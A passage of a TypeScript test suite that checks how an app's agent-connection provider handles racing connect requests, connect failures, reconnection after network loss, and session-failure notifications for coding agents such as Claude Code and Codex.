    expect(h.acpDisconnect).toHaveBeenCalledWith("claude_code-conn")
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    // ...and the newest request is the one actually connecting now.
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.acpConnect.mock.calls[1]![0]).toBe("gemini")

    await act(async () => {
      spawns[1]!()
      await second
    })

    expect(h.store!.getConnection(TAB)?.agentType).toBe("gemini")
  })

  it("spawns nothing for a choice replaced during its preflight", async () => {
    await mountProvider()
    await act(async () => {
      void h.actions!.connect(TAB, "claude_code", "/tmp/x")
      await h.actions!.connect(TAB, "codex", "/tmp/x")
      void h.actions!.connect(TAB, "gemini", "/tmp/x")
    })

    expect(h.acpConnect.mock.calls.map(([agent]) => agent)).toEqual(["gemini"])
    expect(h.store!.getConnection(TAB)?.agentType).toBe("gemini")
  })

  it("replaces a registered connection before its startup finishes", async () => {
    await mountProvider()
    h.acpConnect
      .mockResolvedValueOnce(opened("starting-claude"))
      .mockResolvedValueOnce(opened("starting-codex"))
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    // No connected event has arrived from the first agent's handshake.
    expect(h.store!.getConnection(TAB)?.status).toBe("connecting")

    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("starting-claude")
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.store!.getConnection(TAB)?.agentType).toBe("codex")
    expect(h.store!.getConnection(TAB)?.status).toBe("connecting")
  })

  it("does not notify a failed preflight for a choice the user replaced", async () => {
    await mountProvider()
    let rejectStatus!: (error: Error) => void
    h.acpGetAgentStatus.mockImplementationOnce(
      () =>
        new Promise((_resolve, reject) => {
          rejectStatus = reject
        })
    )
    let first: Promise<void> | undefined
    await act(async () => {
      first = h.actions!.connect(TAB, "claude_code", "/tmp/x")
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    await act(async () => {
      rejectStatus(new Error("old agent configuration failed"))
      await first
    })

    expect(h.store!.getConnection(TAB)?.agentType).toBe("codex")
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.toastError).not.toHaveBeenCalled()
  })
})

describe("connect failures land on the surface that asked", () => {
  // A failed connect never produces a store entry, so its reason used to go
  // only to the status-bar alerts — for a saved conversation the ONLY place it
  // showed. It is a notification now (a toast, kept in the alert list) with
  // the fix beside it, and it is published per key for that surface's
  // connection-status heart.

  /** The toast options a notification was raised with. */
  function toastOptions(call: unknown[] | undefined) {
    return call?.[1] as {
      id: string
      description?: string
      action?: { label: string; onClick: () => void }
      cancel?: { label: string; onClick: () => void }
    }
  }

  it("connects an agent whose version is unknown", async () => {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: null,
      host_tools_agent_mode: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)).toBeDefined()
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("records an agent that isn't installed together with its settings fix", async () => {
    // As the desktop is told: the words alone, without a code.
    h.acpConnect.mockRejectedValueOnce(
      "Claude Code is not installed. Please install it in Agent Settings."
    )
    await mountProvider()
    await act(async () => {
      // What the composer repeats is in the user's language.
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toThrow("blocked.sdkMissing")
    })

    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "claude_code",
      title: "blocked.sdkMissing",
      detail: null,
      opensAgentSettings: true,
    })

    // Notified once, with the way out: the settings page first, a retry second.
    expect(h.toastError).toHaveBeenCalledTimes(1)
    expect(h.toastError.mock.calls[0][0]).toBe("blocked.sdkMissing")
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.id).toBe(`acp-connect:${TAB}`)
    expect(options.action?.label).toBe("actions.openAgentsSettings")
    expect(options.cancel?.label).toBe("actions.retry")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "claude_code",
    })

    // The alert list keeps the lasting fix — not the retry, which acts on the
    // moment and would outlive it there.
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    const alert = h.recordAlert.mock.calls[0][0]
    expect(alert).toMatchObject({
      key: `acp-connect:${TAB}`,
      level: "error",
      message: "blocked.sdkMissing",
    })
    expect(
      alert.actions.map((action: { label: string }) => action.label)
    ).toEqual(["actions.openAgentsSettings"])
  })

  it("records a spawn failure with its reason, and retires it on the next attempt", async () => {
    h.acpConnect.mockRejectedValueOnce(new Error("spawn claude ENOENT"))
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toThrow("spawn claude ENOENT")
    })
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "claude_code",
      title: "connectFailedTitle",
      detail: "spawn claude ENOENT",
      opensAgentSettings: false,
    })
    expect(h.toastError).toHaveBeenCalledWith(
      "connectFailedTitle",
      expect.objectContaining({ description: "spawn claude ENOENT" })
    )

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")
    // The toast that reported it no longer says what is true.
    expect(h.toastDismiss).toHaveBeenCalledWith(`acp-connect:${TAB}`)
  })

  /** A connect the server refused, as the web transport throws it: the parsed
   *  body, with the reason's code (if it has one) as `i18n_key`. */
  function refusal(message: string, code?: string) {
    return {
      code: "task_execution_failed",
      message,
      ...(code ? { i18n_key: `acpConnect.${code}`, i18n_params: {} } : {}),
    }
  }

  it("shows a refused resume in the load-error banner, and only there", async () => {
    const sid = "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47"
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x", sid)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "disconnected",
    })
    h.toastError.mockClear()
    h.recordAlert.mockClear()

    h.acpConnect.mockRejectedValueOnce(
      refusal(`session ${sid} is archived.`, "session_archived")
    )
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "codex", "/tmp/x", sid)
      ).rejects.toThrow("backendErrors.sessionArchived")
    })
    const conn = h.store!.getConnection(TAB)!
    expect(conn.loadError).toBe("backendErrors.sessionArchived")
    expect(conn.loadErrorCommand).toBe(`codex unarchive ${sid}`)
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })

  it("keeps a refused resume for the banner where there is no entry yet", async () => {
    h.acpConnect.mockRejectedValueOnce(
      refusal("thread is held by another client", "session_busy")
    )
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "codex", "/tmp/x", "sess-1")
      ).rejects.toThrow("backendErrors.sessionLoadBusy")
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "codex",
      title: "connectFailedTitle",
      detail: "backendErrors.sessionLoadBusy",
      opensAgentSettings: false,
      loadFailure: { message: "backendErrors.sessionLoadBusy", command: null },
    })
    expect(h.toastError).not.toHaveBeenCalled()

    // The banner's Reload.
    act(() => h.actions!.clearAcpLoadError(TAB))
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
  })

  it("leaves a refusal for what the conversation runs on to the composer", async () => {
    const refused = {
      code: "source_gone",
      message: "gone",
      params: { instance: "claude_code@work", because: "removed" },
    }
    h.acpConnect.mockRejectedValueOnce(refused)
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toBe(refused)
    })
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })

  it("words a code the server answers with as that code's event", async () => {
    const reason = "codex 0.99.0 is installed; 0.166.0 or later is needed"
    h.acpConnect.mockRejectedValueOnce(
      refusal(reason, "agent_runtime_outdated")
    )
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "codex", "/tmp/x", "sess-1")
      ).rejects.toThrow("backendErrors.agentRuntimeOutdated")
    })
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "codex",
      title: "backendErrors.agentRuntimeOutdated",
      detail: reason,
      opensAgentSettings: true,
    })
  })

  it.each([
    ["a code this build doesn't know", "some_future_code"],
    ["no code", undefined],
  ])("shows the agent's own words for %s", async (_what, code) => {
    const words = "the rollout file is unreadable"
    h.acpConnect.mockRejectedValueOnce(refusal(words, code))
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "codex", "/tmp/x", "sess-1")
      ).rejects.toMatchObject({ message: words })
    })
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "codex",
      title: "connectFailedTitle",
      detail: words,
      opensAgentSettings: false,
    })
  })

  it("offers the agent settings when the server finds the agent gone", async () => {
    h.acpConnect.mockRejectedValueOnce(
      refusal("Claude Code is not installed", "sdk_not_installed")
    )
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toThrow("blocked.sdkMissing")
    })
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "claude_code",
      title: "blocked.sdkMissing",
      detail: null,
      opensAgentSettings: true,
    })
    expect(toastOptions(h.toastError.mock.calls[0]).action?.label).toBe(
      "actions.openAgentsSettings"
    )
  })

  it("keeps the desktop's plain string as it is", async () => {
    const reason = "ACP protocol error: Internal error"
    h.acpConnect.mockRejectedValueOnce(reason)
    await mountProvider()
    await act(async () => {
      await expect(
        h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      ).rejects.toBe(reason)
    })
    expect(h.store!.getConnectError(TAB)).toEqual({
      agentType: "claude_code",
      title: "connectFailedTitle",
      detail: reason,
      opensAgentSettings: false,
    })
  })

  it("retries from the toast only while that failure is still the latest", async () => {
    h.acpConnect.mockRejectedValue(new Error("boom"))
    await mountProvider()
    const failOnce = async () => {
      h.toastError.mockClear()
      await act(async () => {
        await expect(
          h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
        ).rejects.toThrow("boom")
      })
      expect(h.store!.getConnectError(TAB)).toBeDefined()
      const options = toastOptions(h.toastError.mock.calls[0])
      // Not a settings problem: Retry is the one way out, so it leads.
      expect(options.action?.label).toBe("actions.retry")
      expect(options.cancel).toBeUndefined()
      expect(options.description).toBe("boom")
      return options.action!.onClick
    }

    const retry = await failOnce()
    h.acpConnect.mockClear()
    await act(async () => {
      retry()
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    // Once the surface lets go, the failure is retired — and a click on the
    // toast it left behind must not spawn an agent for a tab that is gone.
    const stale = await failOnce()
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    h.acpConnect.mockClear()
    await act(async () => {
      stale()
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
  })
})

// A lost answer, or a connection the backend let go of while the phone was
// locked, is not an agent that can't run: the provider asks again by itself,
// and stops once nobody waits for it.
describe("a conversation on a bad network", () => {
  /** A question whose answer never comes: it ends only by its signal. */
  const unanswered = ({ signal }: { signal: AbortSignal }) =>
    new Promise<never>((_resolve, reject) => {
      signal.addEventListener("abort", () => reject(signal.reason))
    })

  const connect = () =>
    h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
  const requestIdOf = (call: number): string =>
    h.acpConnect.mock.calls[call][7].requestId

  beforeEach(() => {
    h.acpFollowConversation.mockResolvedValue(null)
  })

  /** Opens the conversation, with its first snapshot in. */
  async function openConversation(onScreen = true) {
    await mountProvider()
    act(() => {
      h.actions!.registerOpenTabKeys(new Set([TAB]))
      if (onScreen) h.actions!.setActiveKey(TAB)
    })
    await act(connect)
    firstSnapshot("spawned-conn")
  }

  function firstSnapshot(connectionId: string) {
    h.denormalizeSnapshot.mockReturnValue({ ...snapshotBase(), connectionId })
    hydrateSnapshot(latestAttachHandlers(), {
      event_seq: 1,
    } as LiveSessionSnapshot)
  }

  async function letGo() {
    await act(async () => latestAttachHandlers().onDetached("connection_gone"))
  }

  it("asks at once for all it has to know first", async () => {
    await mountProvider()
    h.acpGetAgentStatus.mockImplementation((_agent, asking) =>
      unanswered(asking)
    )
    await act(async () => {
      void connect()
    })

    expect(h.acpGetAgentStatus).toHaveBeenCalledTimes(1)
    expect(h.acpFollowConversation).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnectPending(TAB)).toBeDefined()
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
  })

  it("follows one that another client opened while this one asked", async () => {
    await mountProvider()
    h.acpConnect.mockResolvedValue(opened("theirs", false))
    await act(connect)

    expect(h.store!.getConnection(TAB)).toMatchObject({
      connectionId: "theirs",
      isViewer: true,
    })
    // Closing it here leaves it to them.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("stops asking once the conversation is closed, without a word", async () => {
    await mountProvider()
    h.acpGetAgentStatus.mockImplementation((_agent, asking) =>
      unanswered(asking)
    )
    let connecting: Promise<void> | undefined
    await act(async () => {
      connecting = connect()
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
      await connecting
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnectPending(TAB)).toBeUndefined()
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("ends a connect under way for the one that was asked for after it", async () => {
    await mountProvider()
    h.acpConnect.mockImplementationOnce((...args: unknown[]) =>
      unanswered(args[7] as { signal: AbortSignal })
    )
    let first: Promise<void> | undefined
    await act(async () => {
      first = connect()
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
      await first
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(requestIdOf(1)).not.toBe(requestIdOf(0))
    expect(h.store!.getConnection(TAB)?.agentType).toBe("codex")
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("opens the conversation on screen again when the backend let go of it", async () => {
    await openConversation()
    h.acpConnect.mockResolvedValue(opened("second-conn"))

    act(() => latestAttachHandlers().onDetached("connection_gone"))
    // What it showed stays meanwhile, and it reads as connecting.
    expect(h.store!.getConnection(TAB)).toMatchObject({
      connectionId: "spawned-conn",
      status: "disconnected",
      error: null,
    })
    expect(h.store!.getConnectPending(TAB)).toBeDefined()
    await act(async () => {})

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("second-conn")
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.acpConnect.mock.calls[1].slice(0, 3)).toEqual([
      "claude_code",
      "/tmp/x",
      "sess-1",
    ])
    // A connect of its own: the first one is over.
    expect(requestIdOf(1)).not.toBe(requestIdOf(0))
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("does so too when a keepalive finds the connection gone", async () => {
    vi.useFakeTimers()
    try {
      await openConversation()
      h.acpConnect.mockResolvedValue(opened("second-conn"))
      h.acpTouchConnection.mockResolvedValue(false)
      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.store!.getConnection(TAB)?.connectionId).toBe("second-conn")
    } finally {
      vi.useRealTimers()
    }
  })

  it("leaves a conversation nobody looks at until it is shown", async () => {
    await openConversation(false)
    await letGo()

    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("does not go on opening one that keeps being ended", async () => {
    await openConversation()
    h.acpConnect.mockResolvedValue(opened("second-conn"))
    await letGo()
    firstSnapshot("second-conn")
    await letGo()

    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("asks for the same connect again when its connection was gone before it was seen", async () => {
    await mountProvider()
    act(() => h.actions!.setActiveKey(TAB))
    await act(connect)
    // Asked again by its id, the backend says why the agent did not start.
    h.acpConnect.mockRejectedValue({
      code: "task_execution_failed",
      message: "the agent quit",
    })
    await letGo()

    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(requestIdOf(1)).toBe(requestIdOf(0))
    expect(h.store!.getConnectError(TAB)?.detail).toBe("the agent quit")
  })

  it("waits for a connection that is still being ended before it opens another", async () => {
    await openConversation()
    let ended: () => void = () => {}
    h.acpDisconnect.mockReturnValueOnce(
      new Promise<void>((resolve) => {
        ended = resolve
      })
    )
    h.acpConnect.mockResolvedValue(opened("second-conn"))
    let closing: Promise<boolean> | undefined
    let opening: Promise<void> | undefined
    await act(async () => {
      closing = h.actions!.disconnect(TAB)
      opening = connect()
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    await act(async () => {
      ended()
      await closing
      await opening
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("second-conn")
  })
})

// Everything an agent session reports that is NEWS is a notification — a
// toast, kept in the status-bar alert list — and never a strip under the
// composer (that dock is kept for progress: the retry line and the in-flight
// retry incidents). These pin how the AIR lane is told.
describe("AIR session failures are told as notifications", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  let seq = 0
  function emit(handlers: AttachHandlers, event: Record<string, unknown>) {
    seq += 1
    emitAcpEvent(handlers, {
      seq,
      connection_id: "spawned-conn",
      ...event,
    } as unknown as EventEnvelope)
  }
  function startTurn(handlers: AttachHandlers) {
    emit(handlers, { type: "status_changed", status: "prompting" })
  }
  function failure(overrides: Record<string, unknown> = {}) {
    return {
      id: "t1:error",
      revision: 1,
      category: "access",
      severity: "error",
      title: "Authentication required.",
      actions: ["login"],
      ...overrides,
    }
  }
  function toastOptions(call: unknown[] | undefined) {
    return call?.[1] as {
      id: string
      description?: string
      action?: { label: string; onClick: () => void }
      cancel?: { label: string; onClick: () => void }
    }
  }

  beforeEach(() => {
    seq = 0
  })

  it("gives a lone authRequired verdict its own Sign in button", async () => {
    // claude-agent-acp 0.82.0 / codex-acp 2.0.0 refuse a signed-out prompt with
    // ACP's `authRequired` ALONE — no AIR `access` record, whose button was
    // the only way to reach the agent's settings from the notification.
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: null,
    })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.action?.label).toBe("action.login")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "claude_code",
    })
    // Kept in the alert list too: it opens settings, which works from anywhere.
    const alert = h.recordAlert.mock.calls[0][0]
    expect(
      alert.actions.map((action: { label: string }) => action.label)
    ).toEqual(["action.login"])
  })

  // #1610: the settings have no sign-in of a custom agent.
  it("sends nobody to the settings to sign a custom agent in", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "custom:factory-droid", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "Factory Droid",
      code: "turn_failed_auth_required",
      details: null,
    })
    expect(h.toastError.mock.calls[0][0]).toBe(
      "backendErrors.turnFailedAuthRequiredCustom"
    )
    expect(toastOptions(h.toastError.mock.calls[0]).action?.label).toBe(
      "actions.openAgentsSettings"
    )

    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "Factory Droid",
      code: "agent_auth_required",
      details: null,
    })
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.agentAuthRequiredCustom"
    )
  })

  it("gives no Sign in button to a verdict that is not about credentials", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      details: null,
    })
    expect(toastOptions(h.toastError.mock.calls[0]).action).toBeUndefined()
  })

  it("tells an advisory once — a re-publish of the same words is not news", async () => {
    const handlers = await connectOwner()
    const advisory = failure({
      id: "adv-1",
      category: "unknown",
      severity: "warning",
      title: "Model fallback",
      details: "Switched to claude-sonnet.",
      actions: [],
    })
    emit(handlers, { type: "session_failure", record: advisory })
    emit(handlers, {
      type: "session_failure",
      record: { ...advisory, revision: 2 },
    })

    expect(h.toastWarning).toHaveBeenCalledTimes(1)
    expect(h.toastWarning).toHaveBeenCalledWith(
      "noticeTitle",
      expect.objectContaining({
        id: "acp-failure:spawned-conn:adv-1",
        description: "Switched to claude-sonnet.",
      })
    )
    expect(h.tCalls).toContainEqual([
      "noticeTitle",
      { agent: "Claude Code", title: "Model fallback" },
    ])
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: "acp-failure:spawned-conn:adv-1",
      level: "warning",
      message: "noticeTitle",
      detail: "Switched to claude-sonnet.",
    })
  })

  it("never tells a retry incident — the dock draws that one live", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({
        severity: "warning",
        category: "connection",
        title: "Reconnecting... 1/5",
        actions: [],
      }),
    })
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)!.sessionFailures).toHaveLength(1)
  })

  it("tells a terminal failure with its sign-in button, in the toast and the list", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const options = toastOptions(h.toastError.mock.calls[0])
    expect(options.id).toMatch(/^acp-turn-failure:spawned-conn:/)
    expect(options.action?.label).toBe("action.login")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "claude_code",
    })

    const alert = h.recordAlert.mock.calls[0][0]
    expect(alert).toMatchObject({ key: options.id, level: "error" })
    expect(
      alert.actions.map((action: { label: string }) => action.label)
    ).toEqual(["action.login"])
  })

  it("offers retry / new session only while the conversation view answers them", async () => {
    const handlers = await connectOwner()
    const record = failure({
      category: "connection",
      title: "The connection to Claude was lost.",
      actions: ["retry", "new_session"],
    })

    // No view registered: those buttons would do nothing, so there are none.
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record })
    expect(toastOptions(h.toastError.mock.calls[0]).action).toBeUndefined()

    const handler = vi.fn()
    let unregister = () => {}
    act(() => {
      unregister = h.actions!.registerSessionFailureActions(TAB, handler)
    })
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: { ...record, revision: 2 },
    })
    const options = toastOptions(h.toastError.mock.calls[1])
    expect(options.action?.label).toBe("action.retry")
    expect(options.cancel?.label).toBe("action.newSession")
    act(() => options.action!.onClick())
    expect(handler).toHaveBeenCalledWith("retry")
    act(() => options.cancel!.onClick())
    expect(handler).toHaveBeenCalledWith("new_session")
    // They act on the moment — the alert list never carries them.
    expect(h.recordAlert.mock.calls[1][0]).not.toHaveProperty("actions")

    // Once the view is gone, a click on the toast it left behind is inert.
    handler.mockClear()
    act(() => unregister())
    act(() => options.action!.onClick())
    expect(handler).not.toHaveBeenCalled()
  })

  it("tells one failed turn once — the typed record first, then codeg's verdict", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: "stderr (this turn, last 1 lines):\n  401",
    })

    // One toast: the typed account, with its button.
    expect(h.toastError).toHaveBeenCalledTimes(1)
    const key = toastOptions(h.toastError.mock.calls[0]).id
    // One entry: the verdict only lends it its evidence.
    const alerts = h.recordAlert.mock.calls.map(([alert]) => alert)
    expect(alerts.map((alert) => alert.key)).toEqual([key, key])
    expect(alerts[1]).toMatchObject({
      message: "noticeTitle",
      evidence: "stderr (this turn, last 1 lines):\n  401",
    })
    expect(
      alerts[1].actions.map((action: { label: string }) => action.label)
    ).toEqual(["action.login"])
    // The session's error still says what happened, for the status popover.
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedAuthRequired"
    )
  })

  it("tells one failed turn once — codeg's verdict first, then the typed record", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      details: "stderr tail",
    })
    emit(handlers, { type: "session_failure", record: failure() })

    // The typed record UPDATES the toast on screen (same id) with its wording
    // and button, instead of raising a second one.
    expect(h.toastError).toHaveBeenCalledTimes(2)
    const [first, second] = h.toastError.mock.calls
    expect(first[0]).toBe("backendErrors.turnFailedEmpty")
    expect(second[0]).toBe("noticeTitle")
    expect(toastOptions(second).id).toBe(toastOptions(first).id)
    expect(toastOptions(second).action?.label).toBe("action.login")
    // …and replaces the list entry, keeping the verdict's evidence.
    const last = h.recordAlert.mock.calls[1][0]
    expect(last).toMatchObject({
      key: toastOptions(first).id,
      message: "noticeTitle",
      evidence: "stderr tail",
    })
  })

  it("tells two failures of one turn apart, and joins the verdict to the latest", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({ id: "a", title: "Transport lost." }),
    })
    emit(handlers, {
      type: "session_failure",
      record: failure({ id: "b", title: "Authentication required." }),
    })
    // Neither overwrites the other: two toasts, two entries.
    const [first, second] = h.toastError.mock.calls
    expect(toastOptions(second).id).not.toBe(toastOptions(first).id)

    emit(handlers, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: "stderr tail",
    })
    // The verdict raises nothing new; it lends its evidence to the latest.
    expect(h.toastError).toHaveBeenCalledTimes(2)
    const last =
      h.recordAlert.mock.calls[h.recordAlert.mock.calls.length - 1][0]
    expect(last).toMatchObject({
      key: toastOptions(second).id,
      evidence: "stderr tail",
    })
  })

  it("updates a failure's notification in place when its record is revised", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })
    emit(handlers, {
      type: "session_failure",
      record: failure({ revision: 2, details: "Your session expired." }),
    })
    const [first, second] = h.toastError.mock.calls
    expect(toastOptions(second).id).toBe(toastOptions(first).id)
    expect(toastOptions(second).description).toBe("Your session expired.")
  })

  it("keeps one failure one notification when another surface on its connection closes", async () => {
    // The owner's tab and a canvas card share the connection. Closing the card
    // must not cut the failed turn in two — a second toast for its verdict.
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const owner = latestAttachHandlers()
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 0,
    })
    await act(async () => {
      await h.actions!.connect(
        "canvas-7",
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })
    expect(h.store!.getConnection("canvas-7")?.isViewer).toBe(true)

    startTurn(owner)
    emit(owner, { type: "session_failure", record: failure() })
    await act(async () => {
      await h.actions!.disconnect("canvas-7")
    })
    emit(owner, {
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      details: "stderr tail",
    })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const alerts = h.recordAlert.mock.calls.map(([alert]) => alert)
    expect(new Set(alerts.map((alert) => alert.key)).size).toBe(1)
    // The verdict still joined it — it was not dropped.
    expect(alerts[alerts.length - 1]).toMatchObject({ evidence: "stderr tail" })
    // …and the toast stays: the owner is still looking at that failure.
    expect(h.toastDismiss).not.toHaveBeenCalled()
  })

  it("retires a connection's failure toasts when its owner lets go, viewers or not", async () => {
    // The owner's teardown kills the agent: the failure's toast and its
    // buttons are over even while a viewer surface is still attached.
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const owner = latestAttachHandlers()
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 0,
    })
    await act(async () => {
      await h.actions!.connect(
        "canvas-7",
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })

    startTurn(owner)
    emit(owner, { type: "session_failure", record: failure() })
    const key = toastOptions(h.toastError.mock.calls[0]).id
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.toastDismiss).toHaveBeenCalledWith(key)
  })

  it("retires a failed turn's toast and disarms its buttons when the next prompt starts", async () => {
    // Clicking the old toast's Retry after the user moved on would re-send
    // whatever the LATEST prompt is — the turn that is running now.
    const handlers = await connectOwner()
    const handler = vi.fn()
    act(() => {
      h.actions!.registerSessionFailureActions(TAB, handler)
    })
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({ actions: ["retry"] }),
    })
    const options = toastOptions(h.toastError.mock.calls[0])
